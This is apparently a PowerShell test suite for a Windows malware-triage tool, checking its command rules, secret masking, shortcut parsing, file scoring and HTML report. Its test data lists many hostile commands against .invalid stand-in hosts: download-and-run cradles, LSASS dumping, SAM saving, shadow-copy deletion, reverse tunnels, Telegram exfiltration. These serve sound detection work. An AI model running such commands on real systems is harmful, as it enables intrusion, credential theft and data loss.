<#
.SYNOPSIS
    Tests for Invoke-ThorTriage.ps1.

.DESCRIPTION
    Without parameters this only tests functions. It changes nothing and also
    works on PowerShell for Linux.

    -Plant is for a test machine that you can throw away. It adds harmless
    look-alikes of what malware leaves behind, runs the whole script, checks that
    each one is reported, and removes them again. Nothing it adds ever runs, and
    every address in it ends in .invalid, which cannot exist.

.EXAMPLE
    powershell -ExecutionPolicy Bypass -File .\Test-WindowsTriage.ps1
#>
param(
    [string]$Script = (Join-Path (Split-Path $PSScriptRoot) 'Invoke-ThorTriage.ps1'),
    [switch]$Plant
)
$ErrorActionPreference = 'Stop'
$script:Passed = 0; $script:Failures = @()

function Test-That {
    param([string]$Name, [scriptblock]$Check)
    try { $ok = @(& $Check)[-1]; $why = 'returned false' } catch { $ok = $false; $why = "$($_.Exception.Message) (line $($_.InvocationInfo.ScriptLineNumber))" }
    if ($ok) { $script:Passed++ } else { $script:Failures += "$Name - $why"; Write-Host "FAILED  $Name - $why" -ForegroundColor Red }
}

$tokens = $null; $errors = $null
$syntax = [System.Management.Automation.Language.Parser]::ParseFile($Script, [ref]$tokens, [ref]$errors)
Test-That 'the script has no syntax errors' { $errors.Count -eq 0 }
Test-That 'no block overwrites a parameter because $until and $Until are the same' {
    foreach ($block in $syntax.FindAll({ param($x) $x -is [System.Management.Automation.Language.ScriptBlockAst] -and $x.ParamBlock }, $true)) {
        $names = @($block.ParamBlock.Parameters | ForEach-Object { $_.Name.VariablePath.UserPath })
        foreach ($set in $block.FindAll({ param($x) $x -is [System.Management.Automation.Language.AssignmentStatementAst] }, $true)) {
            $name = [string]$set.Left.VariablePath.UserPath
            if ($names -contains $name -and $names -cnotcontains $name) { throw "$name in line $($set.Extent.StartLineNumber)" }
        }
    }
    $true
}
Test-That 'the script is plain ASCII, which PowerShell 5.1 needs' { -not ([System.IO.File]::ReadAllText($Script) -cmatch '[^\x00-\x7F]') }

. $Script
$ErrorActionPreference = 'Stop'
$script:WinDir = 'C:\Windows'
function Get-Flags { param($Text) return @(Get-CommandLineFlags $Text | ForEach-Object { $_.Reason }) }
function Get-Score { param($Path, $Signature, $Origins, [switch]$Recent, [switch]$Hidden, [switch]$Program, $Original, [switch]$Twin)
    return Get-FileScore ([pscustomobject]@{ Path = $Path; Signature = $Signature; Origins = @($Origins); Recent = [bool]$Recent; Hidden = [bool]$Hidden; Program = [bool]$Program; OriginalName = $Original; WindowsTwin = [bool]$Twin; Commands = $null })
}

# ---- Command rules ----
$bad = @(
    'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'
    'powershell -c "iex (iwr https://bad.invalid/a.ps1)"'
    "powershell IEX (New-Object Net.WebClient).DownloadString('http://bad.invalid/a')"
    'mshta.exe https://bad.invalid/captcha'
    'mshta vbscript:Execute("x")'
    'regsvr32 /s /n /u /i:http://bad.invalid/file.sct scrobj.dll'
    'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication "'
    'certutil -urlcache -split -f http://bad.invalid/a.exe a.exe'
    'bitsadmin /transfer job https://bad.invalid/a.exe C:\Users\Public\a.exe'
    'msiexec /q /i https://bad.invalid/a.msi'
    'wscript.exe C:\Users\x\AppData\Roaming\a.js'
    'vssadmin delete shadows /all /quiet'
    'wmic shadowcopy delete'
    'bcdedit /set {default} recoveryenabled no'
    'rundll32 C:\windows\system32\comsvcs.dll, MiniDump 624 C:\temp\l.dmp full'
    'reg save HKLM\SAM C:\temp\sam'
    'wevtutil cl Security'
    'powershell Add-MpPreference -ExclusionPath C:\Users\Public'
    'net user helper Passw0rd! /add'
    'net localgroup administrators helper /add'
    'schtasks /create /sc minute /tn x /tr C:\Users\Public\a.exe'
    'cmd.exe /c echo abc > \\.\pipe\abc'
    'xmrig.exe -o stratum+tcp://pool.invalid:3333'
    'ssh -R 9999:localhost:3389 user@bad.invalid'
    'curl https://api.telegram.org/bot123:abc/sendDocument -F document=@a.zip'
    'conhost.exe --headless powershell -file C:\x.ps1'
    'finger user@bad.invalid | cmd'
    'm^s^h^t^a https://bad.invalid/a'
    '"ms"hta https://bad.invalid/a'
    'p"owershel"l "-enc" SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'
    'i`ex (iw`r https://bad.invalid/a.ps1)'
    "&('ie'+'x') (New-Object Net.WebClient).('Down'+'loadString')('http://bad.invalid/a')"
)
foreach ($c in $bad) { Test-That "reported: $c" { (Get-Flags $c).Count -ge 1 }.GetNewClosure() }
$good = @(
    'C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule'
    '"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --lang=en-US'
    'C:\Windows\System32\rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL'
    'powershell.exe -ExecutionPolicy Bypass -File C:\Tools\backup.ps1'
    'C:\Windows\System32\msiexec.exe /V'
    'git.exe fetch https://github.com/example/example.git'
    'net user'
    'ssh user@server.example'
    'curl.exe -o file.zip https://example.com/file.zip'
    'vssadmin list shadows'
    'reg query HKLM\SOFTWARE'
    '"C:\Program Files\Windows Defender\MpCmdRun.exe" -Scan -ScanType 1'
    'findstr /r "^powershell" notes.txt'
    '{"main.js":"foo.exe","style.css":"b.dll"}'
    'cmd /c "echo one ^& echo two"'
)
foreach ($c in $good) { Test-That "not reported: $c" { (Get-Flags $c).Count -eq 0 }.GetNewClosure() }
Test-That 'a command hidden behind very long padding is still found' {
    $hit = @(Get-CommandLineFlags (('A' * 30000) + ' & mshta.exe https://bad.invalid/x ' + ('B' * 30000)))
    $hit.Count -eq 1 -and $hit[0].Shown -match 'mshta' -and $hit[0].Shown.Length -lt 1500
}
Test-That 'breaking up words to hide a command is reported too' {
    $broken = 'breaks up its words, so that a search does not find them'
    (Get-Flags 'm^s^h^t^a https://bad.invalid/a') -contains $broken -and (Get-Flags 'cmd /c "mshta" "https://bad.invalid/a"') -notcontains $broken
}
Test-That 'what Base64 says is checked and shown' {
    $code = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('i`ex (iw`r https://bad.invalid/a.ps1)'))
    $hits = @(Get-CommandLineFlags "powershell -enc $code")
    $hits.Count -eq 3 -and @($hits | Where-Object { $_.Shown -like 'powershell -enc * ... decoded: iex (iwr https://bad.invalid/a.ps1)' }).Count -eq 2
}
Test-That 'crafted text cannot stall the rules' {
    $w = [System.Diagnostics.Stopwatch]::StartNew()
    foreach ($t in ('powershell ' * 30000), ('curl https: ' * 30000), ('$env:temp;' * 30000), ('\' * 300000), ('cmd echo ' * 30000), ('a^' * 150000), ('a"' * 150000), ('QUFB' * 75000)) { [void](Get-CommandLineFlags $t) }
    $w.Elapsed.TotalSeconds -lt 40
}

# ---- What a web page asks people to paste ----
Test-That 'pasted commands are recognised' {
    (Test-PastedCommand 'mshta https://bad.invalid/verify # I am not a robot') -and
    (Test-PastedCommand 'powershell -w h -c "curl.exe bad.invalid/a|iex"') -and
    (Test-PastedCommand 'cmd /c start /min curl bad.invalid/x -o %temp%\a.bat && %temp%\a.bat') -and
    (Test-PastedCommand 'msiexec /i https://bad.invalid/a.msi /qn')
}
Test-That 'ordinary Run box entries are left alone' {
    -not (Test-PastedCommand 'regedit') -and -not (Test-PastedCommand 'cmd') -and -not (Test-PastedCommand '\\nas\share') -and
    -not (Test-PastedCommand 'services.msc') -and -not (Test-PastedCommand 'https://example.com') -and -not (Test-PastedCommand 'powershell')
}

# ---- Secrets ----
$secrets = @{
    'app.exe --password hunter22'                             = 'hunter22'
    'net user bob Sommer2024! /add'                           = 'Sommer2024'
    'net use Z: \\nas\share Geheim99 /user:bob'               = 'Geheim99'
    'curl -u bob:Geheim99 https://example.com'                = 'Geheim99'
    'curl https://bob:Geheim99@example.com/'                  = 'Geheim99'
    'curl -H "Authorization: Bearer abcdefgh12345678"'        = 'abcdefgh12345678'
    'set VT_API_KEY=0123456789abcdef'                         = '0123456789abcdef'
    'https://api.telegram.org/bot12345:AAEabc/sendMessage'    = 'AAEabc'
    'tool ghp_abcdefghijklmnopqrstuvwxyz0123456789'           = 'ghp_abcdef'
    'plink -pw Geheim99x host; mysql --password=Geheim99x'    = '--password=Geheim99x'
}
foreach ($s in $secrets.Keys) { $v = $secrets[$s]; Test-That "hidden in: $s" { $o = Protect-Secret $s; $o -notmatch [regex]::Escape($v) -and $o -match '\[hidden\]' }.GetNewClosure() }
Test-That 'ordinary text is not changed' { (Protect-Secret 'C:\Program Files\App\app.exe --mode fast -p 8080x') -match 'app\.exe --mode fast' }

# ---- Paths ----
Test-That 'finds the program in a command' {
    (Resolve-CommandPath '"C:\Program Files\A\a.exe" -x') -eq 'C:\Program Files\A\a.exe' -and
    (Resolve-CommandPath 'C:\Program Files\A B\a.exe -x') -eq 'C:\Program Files\A B\a.exe' -and
    (Resolve-CommandPath '\??\C:\Windows\x.sys') -eq 'C:\Windows\x.sys' -and
    (Resolve-CommandPath '\SystemRoot\System32\drivers\x.sys') -eq 'C:\Windows\System32\drivers\x.sys' -and
    (Resolve-CommandPath 'system32\drivers\x.sys') -eq 'C:\Windows\system32\drivers\x.sys' -and
    (Resolve-CommandPath 'explorer.exe') -eq 'C:\Windows\explorer.exe'
}
Test-That 'finds a script in the arguments' { @(Get-CommandTargets 'powershell.exe -File "C:\Users\x y\evil.ps1"') -contains 'C:\Users\x y\evil.ps1' }
foreach ($c in '\\?\C:\a\b.exe -x', '\\.\C:\a\b.exe', '\\localhost\C$\a\b.exe', '\\?\UNC\127.0.0.1\C$\a\b.exe', 'C:/a/b.exe /c', '"C:/a/b.exe" /c', '\\?\GLOBALROOT\Device\HarddiskVolume3\a\b.exe', 'rundll32.exe \\?\C:\a/b.exe,x') {
    Test-That "finds the file in: $c" { @(Get-CommandTargets $c) -contains 'C:\a\b.exe' }.GetNewClosure()
}
Test-That 'crafted paths cannot stall the script' {
    $w = [System.Diagnostics.Stopwatch]::StartNew()
    foreach ($t in ('\\?\c:\' * 30000), ('c:\a ' * 40000), ('c:/a ' * 40000 + '"'), ('"c:/a' * 40000), ('curl -u ' * 25000)) { [void](Get-CommandTargets $t); [void](Test-PastedCommand $t) }
    $w.Elapsed.TotalSeconds -lt 40
}
if ($env:OS -eq 'Windows_NT') { Test-That 'registry values are found, and made-up names of keys cannot stall the script' {
    $w = [System.Diagnostics.Stopwatch]::StartNew(); $nt = 'SOFTWARE\Microsoft\Windows NT\CurrentVersion'
    foreach ($top in 'HKLM:', 'Registry::HKEY_LOCAL_MACHINE', 'Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE') { if ((Get-RegValue "$top\$nt" 'SystemRoot') -ne $env:SystemRoot) { throw $top } }
    if ((Get-ValueNames "HKLM:\$nt") -notcontains 'SystemRoot' -or $null -ne (Get-RegValue "HKLM:\$nt\no such key" 'a') -or $null -ne (Get-RegValue "HKLM:\$nt" 'no such value')) { throw 'missing keys' }
    $found = @(foreach ($v in ('\\?\c:\' * 30000), ('\\?\c:\' * 250), ('"c:/a ' * 30000), ('a/' * 900), ('x' * 1900)) { Get-ComLibrary $v })
    $found.Count -eq 0 -and $w.Elapsed.TotalSeconds -lt 5
} }
Test-That 'a time that no calendar has becomes a question mark' { (ConvertFrom-FileTime -1) -eq '?' -and (ConvertFrom-FileTime 9000000000000000000) -eq '?' -and (ConvertFrom-FileTime 130000000000000000).Year -eq 2012 }
Test-That 'a path on another computer stays as it is' { (Resolve-CommandPath '\\nas\a\b.exe') -eq '\\nas\a\b.exe' }

# ---- Shortcuts ----
function New-Link { param([string]$Folders, [string]$Path, [string]$Variables, [string]$Arguments, [int]$More = 0)
    # A .lnk file. It can name its target in three places: as a list of folders, as a path and with variables.
    $wide = [System.Text.Encoding]::Unicode; $narrow = [System.Text.Encoding]::GetEncoding(28591)
    $flags = 160; $body = @()
    if ($Folders) {
        $flags += 1; $list = @(25, 0, 0x2f) + $narrow.GetBytes($Folders.Substring(0, 3)) + @(0) * 19
        foreach ($n in $Folders.Substring(3) -split '\\') {
            $long = $wide.GetBytes("$n`0")
            $item = @(0x32, 0) + @(0) * 10 + $narrow.GetBytes("SHORT~1`0") + [BitConverter]::GetBytes([uint16](48 + $long.Length)) + @(9, 0, 4, 0, 0xef, 0xbe) + @(0) * 38 + $long + @(20, 0)
            $list += [BitConverter]::GetBytes([uint16]($item.Length + 2)) + $item
        }
        $body += [BitConverter]::GetBytes([uint16]($list.Length + 2)) + $list + @(0, 0)
    }
    if ($Path) {
        $flags += 2; $name = $narrow.GetBytes("$Path`0")
        foreach ($n in (29 + $name.Length), 28, 1, 0, 28, 0, (28 + $name.Length)) { $body += [BitConverter]::GetBytes([int]$n) }
        $body += $name + @(0)
    }
    $body += [BitConverter]::GetBytes([uint16]$Arguments.Length) + $wide.GetBytes($Arguments)
    if ($Variables) {
        $flags += 0x200; $block = New-Object byte[] 788
        ([byte[]]@(20, 3, 0, 0, 1, 0, 0, 160)).CopyTo($block, 0); $wide.GetBytes($Variables).CopyTo($block, 268); $body += $block
    }
    $file = [System.IO.Path]::GetTempFileName()
    [System.IO.File]::WriteAllBytes($file, [byte[]](@(76, 0, 0, 0) + @(0) * 16 + [BitConverter]::GetBytes([int]$flags) + @(0) * 52 + $body + @(0) * (4 + $More)))
    try { return (Read-Shortcut $file) } finally { [System.IO.File]::Delete($file) }
}
Test-That 'a shortcut with a list of folders is read' { $l = New-Link -Folders 'C:\Users\Long name of a person\a b.exe' -Arguments '-x "1 2"'; ($l.Targets -join '|') -eq 'C:\Users\Long name of a person\a b.exe' -and $l.Arguments -eq '-x "1 2"' }
Test-That 'a shortcut with a path is read' { $l = New-Link -Path 'C:\a\b.exe'; ($l.Targets -join '|') -eq 'C:\a\b.exe' -and $l.Arguments -eq '' }
Test-That 'a shortcut with variables is read, and all its names are kept' { ((New-Link -Path 'C:\a\b.exe' -Folders 'C:\c.exe' -Variables '%windir%\d.exe').Targets -join '|') -eq '%windir%\d.exe|C:\c.exe|C:\a\b.exe' }
Test-That 'quotation marks around a name are left out' { ((New-Link -Variables '"%windir%\d.exe"').Targets -join '|') -eq '%windir%\d.exe' }
Test-That 'a long command is not cut' { (New-Link -Path 'C:\a\b.exe' -Arguments ((' ' * 5000) + 'end')).Arguments.Length -eq 5003 }
Test-That 'a name in an old alphabet is not compared' { ((New-Link -Path "C:\$([char]0xcf).exe" -Folders "C:\$([char]0x41f).exe").Targets -join '|') -eq "C:\$([char]0x41f).exe" }
Test-That 'other files are not taken for shortcuts' { try { [void](Read-Shortcut $Script); $false } catch { $_ -match 'not a shortcut' } }
$env:TriageShell = $cmd = 'C:\Windows\System32\cmd.exe'; $chrome = 'C:\Program Files\Google\Chrome\Application\chrome.exe'
foreach ($c in @('invoice.pdf', 'downloads', @($cmd), '/c start x', '90'), @('Notes', 'desktop', @($cmd), '/k cd C:\work', ''), @('Notes', 'downloads', @($cmd), '/k cd C:\work', '60'),
    @('Photos', 'usb', @($cmd), '/c start x', '85'), @('Report', 'desktop', @($cmd), ((' ' * 50) + '/c x'), '90'), @('Report', 'desktop', @($cmd), '/c mshta https://bad.invalid', '100'),
    @('Report', 'startup', @($cmd), '/c mshta https://bad.invalid', ''), @('Report', 'desktop', @('C:\Windows\explorer.exe', $cmd), '', '75'), @('letter.txt', 'desktop', @('C:\a\letter.txt'), '', ''),
    @('Google Chrome', 'menu', @($chrome), '', ''), @('Google Chrome', 'menu', @($chrome), 'https://bad.invalid', '60'), @('Google Chrome', 'menu', @($chrome), '--load-extension=C:\x', '75'),
    @('News', 'desktop', @($chrome), 'https://news.example', ''), @('Mail', 'desktop', @($chrome), '--app-id=abc', ''), @('Google Chrome', 'desktop', @('C:\Users\a\AppData\x.exe'), '', '70'),
    @('invoice.pdf', 'desktop', @('%TriageShell%', $cmd), '/c x', '90'), @('Opera Browser', 'menu', @('C:\Users\a\AppData\Local\Programs\Opera\launcher.exe'), '', ''), @('No target', 'menu', @(), '', '')) {
    Test-That "shortcut $($c[0]) in $($c[1]): $($c[2] -join ', ') $(([string]$c[3]).Trim())" { $s = @(Test-Shortcut $c[0] $c[1] $c[2] $c[3] 900 | ForEach-Object { $_.Score }) -join ','; if ($s -ne $c[4]) { throw "scored '$s'" }; $true }.GetNewClosure()
}
Test-That 'a shortcut with a program inside is reported' { @(Test-Shortcut 'Manual' 'desktop' @('C:\a.exe') '' 300000)[0].Reason -match '292 KB' }
foreach ($c in @('.url', "[InternetShortcut]`r`nURL=https://example.com/`r`nIconFile=https://example.com/favicon.ico", ''), @('.url', "[InternetShortcut]`r`nURL=file://nas/photos", ''), @('.url', "[InternetShortcut]`r`nURL=file:///C:/a/x.exe", ''),
    @('.url', "[InternetShortcut]`nURL=file://bad.invalid@80/x/a.zip", '85'), @('.url', "[InternetShortcut]`nURL=file://bad.invalid/x/a.exe", '85'), @('.url', "[InternetShortcut]`nURL=https://x.example/`nIconFile=\\192.0.2.1\a\b.ico", '70'),
    @('.url', "[InternetShortcut]`nURL=C:\Windows\a.exe`nWorkingDirectory=\\bad.invalid@ssl@443\DavWWWRoot\x", '90'), @('.scf', "[Shell]`nCommand=2`nIconFile=\\192.0.2.1\a\b.ico", '70'),
    @('.library-ms', '<libraryDescription><url>\\192.0.2.1\a</url>', '70'), @('.library-ms', '<url>knownfolder:{FDD39AD0-238F-46AF-ADB4-6C85480369C7}</url>', '')) {
    Test-That "link file $($c[0]) with $(($c[1] -split '\s+')[-1])" { $s = @(Test-LinkFile $c[0] $c[1] | ForEach-Object { $_.Score }) -join ','; if ($s -ne $c[2]) { throw "scored '$s'" }; $true }.GetNewClosure()
}

# ---- Ranking ----
Test-That 'a signed program scores nothing, wherever it is' { (Get-Score 'C:\Users\x\AppData\Local\Temp\setup.exe' 'Valid' @('running', 'autorun') -Recent).Score -eq 0 }
Test-That 'a file changed after signing is High' { (Get-Score 'C:\Users\x\AppData\Roaming\a.exe' 'HashMismatch' @('autorun')).Score -ge 80 }
Test-That 'a certificate that ran out counts about as much as none, a false one more' {
    $none, $late, $wrong = 'NotSigned', 'Expired', 'NotTrusted' | ForEach-Object { (Get-Score 'C:\Users\x\Downloads\a.exe' $_ @('found')).Score }
    $late -ge $none -and $late -lt 50 -and $wrong -ge 50
}
Test-That 'a Windows name outside Windows is High' { (Get-Score 'C:\Users\Public\svchost.exe' 'NotSigned' @('running')).Score -ge 80 }
Test-That 'an unsigned program that starts by itself is Medium' { $s = (Get-Score 'C:\Users\x\AppData\Roaming\a.exe' 'NotSigned' @('autorun')).Score; $s -ge 50 -and $s -lt 80 }
Test-That 'an unsigned tool on its own is Low' { (Get-Score 'C:\Users\x\Documents\tool.exe' 'NotSigned' @('found')).Score -lt 50 }
Test-That 'a double extension is reported' { (Get-Score 'C:\Users\x\Downloads\invoice.pdf.exe' 'NotSigned' @('found')).Score -ge 80 }
Test-That 'a renamed Windows tool is reported although it is signed' { (Get-Score 'C:\Users\Public\helper.exe' 'Valid' @('found') -Original 'PowerShell.EXE').Score -ge 60 }
Test-That 'the tool under its own name is not' { (Get-Score 'C:\Users\x\powershell.exe' 'Valid' @('found') -Original 'PowerShell.EXE.MUI').Score -eq 0 }
Test-That 'a program disguised as a data file is reported' { (Get-Score 'C:\ProgramData\x\update.dat' 'NotSigned' @('found') -Program).Score -ge 45 }
Test-That 'an icon of Windows Installer is not, unless it lies elsewhere' {
    $icon, $other = 'C:\Windows\Installer\{6FF12BB3-1207-4575-B263-642D44C019A7}\app.ico', 'C:\Windows\Temp\app.ico' | ForEach-Object { (Get-Score $_ 'NotSigned' @('shortcut') -Program -Recent).Score }
    $icon -lt 40 -and $other -ge 50
}
Test-That 'a library that shadows a Windows one is reported' { (Get-Score 'C:\Users\x\AppData\Roaming\App\version.dll' 'NotSigned' @('loaded') -Twin -Recent).Score -ge 80 }

# ---- Indicators ----
$list = Join-Path ([System.IO.Path]::GetTempPath()) "iocs-$PID.txt"
[System.IO.File]::WriteAllText($list, (@('# a comment', ('AB' * 32), '198.51.100.7,known server', '203.0.113.0/24', 'hxxp://bad[.]invalid/x/y', 'evil.invalid;stealer', 'name:dropper.exe', 'name:secret plans.txt', '127.0.0.1', '???') -join "`r`n"))
$script:Indicators = Import-Indicators $list
[System.IO.File]::Delete($list)
Test-That 'crafted text cannot stall the search for them' {
    $w = [System.Diagnostics.Stopwatch]::StartNew()
    foreach ($t in ('a.b.c.' * 20000), ('x' * 200000), ('1.' * 60000)) { if ("$(Find-Indicator "$t evil.invalid")" -ne 'evil.invalid (stealer)') { return $false } }
    $w.Elapsed.TotalSeconds -lt 20
}
Test-That 'indicator list is read' { $script:Indicators.Total -eq 7 -and $script:Indicators.Skipped -eq 2 }
Test-That 'indicators are found' {
    @(Find-Indicator 'x connects to 198.51.100.7:443').Count -eq 1 -and @(Find-Indicator 'to 203.0.113.77').Count -eq 1 -and
    @(Find-Indicator 'a.b.evil.invalid').Count -eq 1 -and @(Find-Indicator 'get http://bad.invalid/x/y?z').Count -eq 1 -and
    @(Find-Indicator 'C:\Users\x\Dropper.exe').Count -eq 1 -and @(Find-Indicator ('ab' * 32)).Count -eq 1 -and
    @(Find-Indicator 'notepad "D:\x\Secret Plans.txt"').Count -eq 1
}
Test-That 'near misses are not' {
    @(Find-Indicator '198.51.100.70').Count -eq 0 -and @(Find-Indicator 'notevil.invalid').Count -eq 0 -and
    @(Find-Indicator 'D:\top-secret plans.txt').Count -eq 0 -and @(Find-Indicator 'D:\secret plans.txt.bak').Count -eq 0 -and
    @(Find-Indicator 'evil.invalid.example').Count -eq 0 -and @(Find-Indicator 'mydropper.exe').Count -eq 0 -and @(Find-Indicator '203.0.114.1').Count -eq 0
}
Test-That 'the note of an indicator is shown' { @(Find-Indicator '198.51.100.7')[0] -match 'known server' }
$Iocs = 'list'; $script:Findings.Clear()
$script:Evidence['File ranking'] = @([pscustomobject]@{ Path = 'C:\a\dropper.exe' }); $script:Evidence['Program search'] = @('C:\a\dropper.exe', 'C:\b\dropper.exe', 'C:\b\fine.exe')
$script:Evidence['File names'] = @('C:\a\dropper.exe', 'C:\b\dropper.exe', 'C:\c\Secret Plans.txt')
[void]@(Compare-Indicators)
Test-That 'a file on the list is reported once per place' { (@($script:Findings | ForEach-Object { $_.Target } | Sort-Object) -join '|') -eq 'C:\a\dropper.exe|C:\b\dropper.exe|C:\c\Secret Plans.txt' }
$tree = [System.IO.Path]::Combine([System.IO.Path]::GetTempPath(), "names-$PID")
foreach ($f in 'top.exe', 'pagefile.sys', 'a/inner.exe', 'a/b/Secret Plans.txt', 'a/b/other.txt', 'left out/Secret Plans.txt') {
    $f = [System.IO.Path]::Combine($tree, $f); [void][System.IO.Directory]::CreateDirectory([System.IO.Path]::GetDirectoryName($f)); [System.IO.File]::WriteAllText($f, 'text')
}
Test-That 'programs at the top of the drive are looked at, without its folders and the copies of the memory' { "$(Find-ProgramFiles -Flat $tree -Minutes 1 | ForEach-Object { Split-Path $_ -Leaf })" -eq 'top.exe' }
Test-That 'every file with a name on the list is found' {
    $found = @(Find-ListedName -Root $tree -Skip ([System.IO.Path]::Combine($tree, 'left out')) -Minutes 1)
    $found.Count -eq 1 -and $found[0] -like '*Secret Plans.txt' -and $found[0] -notlike '*left out*'
}
Remove-Item -LiteralPath $tree -Recurse -Force
$script:Indicators = $null; $Iocs = ''; $script:Evidence.Clear(); $script:Findings.Clear()

# ---- Processes, with made-up ones ----
function Get-CimInstance { param($ClassName, $ErrorAction)
    foreach ($p in @(4, 'services.exe', 1, ''), @(5, 'lsass.exe', 1, ''), @(6, 'lsass.exe', 1, ''), @(7, 'winword.exe', 1, ''), @(8, 'cmd.exe', 7, 'cmd /c echo'), @(9, 'svchost.exe', 4, 'svchost.exe -k netsvcs'), @(10, 'svchost.exe', 7, 'svchost.exe')) {
        [pscustomobject]@{ ProcessId = $p[0]; Name = $p[1]; ParentProcessId = $p[2]; CommandLine = $p[3]; ExecutablePath = ''; CreationDate = (Get-Date).AddMinutes($p[0]) }
    }
}
function Invoke-CimMethod { throw 'not here' }
[void]@(Get-ProcessEvidence)
Remove-Item Function:\Get-CimInstance, Function:\Invoke-CimMethod
Test-That 'odd processes are reported, normal ones are not' {
    (@($script:Findings | ForEach-Object { $_.Title } | Sort-Object) -join '|') -eq '2 copies of lsass.exe are running|Pretends to be a Windows service: svchost.exe (PID 10)|winword.exe started cmd.exe (PID 8)'
}
$script:Findings.Clear()

# ---- Baseline ----
$old = @([pscustomobject]@{ Name = 'Services'; Status = 'OK'; Keys = @('a', 'b'); Score = 50 }, [pscustomobject]@{ Name = 'Drivers'; Status = 'FAILED'; Keys = @(); Score = 50 })
$new = @([pscustomobject]@{ Name = 'Services'; Status = 'OK'; Keys = @('B', 'c'); Score = 50 }, [pscustomobject]@{ Name = 'Drivers'; Status = 'OK'; Keys = @('x'); Score = 50 }, [pscustomobject]@{ Name = 'New'; Status = 'OK'; Keys = @('y'); Score = 50 })
$diff = @(Compare-Snapshot -Old $old -New $new)
Test-That 'baseline shows what was added and removed' { @($diff | Where-Object { $_.Section -eq 'Services' -and $_.Change -eq 'Added' })[0].Item -eq 'c' -and @($diff | Where-Object { $_.Change -eq 'Removed' })[0].Item -eq 'a' }
Test-That 'a failed check is never compared' { @($diff | Where-Object { $_.Section -eq 'Drivers' })[0].Change -eq 'Not compared' }
Test-That 'a new area is not reported as a change' { @($diff | Where-Object { $_.Section -eq 'New' })[0].Change -eq 'Not compared' }
$new[0].Status = 'PARTIAL'
Test-That 'a partial check cannot prove that something was removed' { @(Compare-Snapshot -Old $old -New $new | Where-Object { $_.Change -eq 'Removed' }).Count -eq 0 }

# ---- Findings and report ----
Test-That 'the same finding keeps its ID, a changed file gets a new one' {
    $a = [pscustomobject]@{ Category = 'Process'; Title = 'Suspicious command: x.exe (PID 12)'; Target = 'x'; Sha256 = ''; Id = '' }
    $b = [pscustomobject]@{ Category = 'Process'; Title = 'Suspicious command: x.exe (PID 99)'; Target = 'x'; Sha256 = ''; Id = '' }
    $c = [pscustomobject]@{ Category = 'File'; Title = 'x'; Target = 'x'; Sha256 = '11'; Id = '' }
    $d = [pscustomobject]@{ Category = 'File'; Title = 'x'; Target = 'x'; Sha256 = '22'; Id = '' }
    foreach ($f in $a, $b, $c, $d) { Set-FindingId $f }
    $a.Id -eq $b.Id -and $c.Id -ne $d.Id -and $a.Id.Length -eq 24
}
$script:Findings.Clear(); $script:Coverage.Clear()
Test-That 'no findings and full coverage' { $v = Get-Verdict; $v.ExitCode -eq 0 -and $v.Text -notmatch 'clean' }
Invoke-Check 'Needs something else' { throw 'SKIP: no reason' } 6>$null
Invoke-Check 'Turned off' { throw 'NONE: not asked for' } 6>$null
Invoke-Check 'Broken' { throw 'oops' } 6>$null
Test-That 'gaps are counted, checks that were not needed are not' { $v = Get-Verdict; $v.Gaps -eq 2 -and $v.ExitCode -eq 2 -and $v.Coverage -match '^2 checks were' }
Add-Finding 85 'File' '<script>alert(1)</script>' 'C:\<b>x</b>&"' 'token=abcdef123456' '' ('ab' * 32)
Test-That 'one High finding is worded correctly' { $v = Get-Verdict; $v.Text -like '1 high-severity finding needs review*' -and $v.ExitCode -eq 1 }
$html = New-HtmlReport -Verdict (Get-Verdict) -Findings $script:Findings -Changes @() -Timeline @()
Test-That 'the report cannot be tricked into running code' { $html -notmatch '<script' -and $html -notmatch '<b>x' -and $html -match '&lt;script&gt;' -and $html -match "default-src 'none'" }
Test-That 'the report hides secrets' { $html -notmatch 'abcdef123456' }
Test-That 'a spreadsheet does not run a cell as a formula' { (Protect-CsvCell '=cmd|x') -notmatch '^=' }
Test-That 'browser settings with keys in both cases can be read' { $j = ConvertFrom-JsonText '{"a":{"id":1},"A":{"id":2}}'; $j['a']['id'] -eq 1 -and $j['A']['id'] -eq 2 }
Test-That 'browser settings with pieces of another type only cost their own entry' {
    $top = [System.IO.Path]::Combine([System.IO.Path]::GetTempPath(), "triage-test-$PID")
    function Get-People { [pscustomobject]@{ Name = 'ana'; Folder = $top; Registry = $null } }
    $chrome = [System.IO.Path]::Combine($top, 'AppData', 'Local', 'Google', 'Chrome', 'User Data')
    $files = @{
        'One' = '{"extensions":{"settings":{"a":5,"b":"x","c":{"location":"x","path":"p","manifest":"m"},"d":{"location":[4],"path":7,"manifest":[1]},"e":{"location":1e300,"path":"p"},"z":{"location":4,"path":"C:\\x","manifest":{"name":"Helper","permissions":7}}}}}'
        'Two' = '{"extensions":"none"}'; 'Three' = '{"extensions":{"settings":[1]}}'; 'Four' = '{"extensions":{"settings":null}}'; 'Five' = '[1,2]'; 'Six' = '{'
    }
    $script:Findings.Clear(); $script:Partial.Clear()
    try {
        foreach ($name in $files.Keys) { [void](New-Item -ItemType Directory -Path "$chrome\$name" -Force); [System.IO.File]::WriteAllText([System.IO.Path]::Combine($chrome, $name, 'Preferences'), $files[$name]) }
        $firefox = [System.IO.Path]::Combine($top, 'AppData', 'Roaming', 'Mozilla', 'Firefox', 'Profiles', 'p'); [void](New-Item -ItemType Directory -Path $firefox -Force)
        [System.IO.File]::WriteAllText([System.IO.Path]::Combine($firefox, 'extensions.json'),
            '{"addons":[5,"x",[1],{"type":"extension","defaultLocale":"y","signedState":"z","installDate":"never","id":["b"]},{"type":"extension","signedState":2,"installDate":1e300,"id":"c"},{"type":"extension","signedState":0,"id":"coupons@bad.invalid"}]}')
        $rows = @(Get-BrowserEvidence)
    } finally { Remove-Item -LiteralPath $top -Recurse -Force }
    $titles = @($script:Findings | ForEach-Object { $_.Title }) -join '|'
    if ($rows.Count -ne 7 -or $script:Partial.Count -notin 1, 2 -or $titles -notlike '*developer mode: Helper*' -or $titles -notlike '*not signed by Mozilla: coupons@bad.invalid*') { throw "$($rows.Count) rows, $($script:Partial -join '; '), $titles" }
    $script:Findings.Clear(); $script:Partial.Clear()
